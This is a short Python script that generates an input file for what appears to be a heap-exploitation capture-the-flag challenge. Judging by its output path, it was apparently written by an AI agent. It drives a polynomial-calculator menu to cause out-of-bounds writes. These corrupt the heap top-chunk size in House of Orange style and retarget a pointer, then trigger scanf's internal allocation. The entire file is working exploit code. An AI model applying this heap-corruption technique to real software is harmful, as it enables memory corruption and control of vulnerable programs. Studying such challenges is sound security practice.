#!/usr/bin/env python3
from pathlib import Path

MOD = 0x88000001
OLD_TOP = 0x1f6c1  # top size when OOB chunk is at ...b740 and top header at ...b940
TARGET = 0x6c1     # chunksize 0x6c0 makes ...b940 + 0x6c0 == next page
C = (TARGET * pow(OLD_TOP, -1, MOD)) % MOD

out = []

def add_poly(idx, deg, coeff):
    out.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        out.append(str(coeff if i == 0 else 0))

def mul(a, b):
    out.extend(["2", str(a), str(b)])

# idx0 length 0xf0 for ptr253 low-byte retargeting.
add_poly(0, 15, 1)
add_poly(2, 16, 1)
for _ in range(14):
    mul(2, 0)

# Constant multiplier for current top size -> 0x6c1.
add_poly(1, 0, C)

# Fill so OOB 253 is the 11th polynomial chunk, expected user ptr ...b740.
for idx in range(3, 10):
    add_poly(idx, 0, 1)

mul(0, 253)  # ptr253 low byte -> 0xf0, starts write at ...b7f0
mul(1, 253)  # top header at ...b940 size -> 0x6c1

# Trigger scanf("%u") scratch malloc(2048), larger than fake top 0x6c0.
out.extend(["4", "9" * 4096])
out.append("5")

Path("/work/solve/attempt-codex-01/scanf_orange_probe.in").write_text("\n".join(out) + "\n")
print(f"old_top={OLD_TOP:#x} target={TARGET:#x} multiplier={C:#x}")
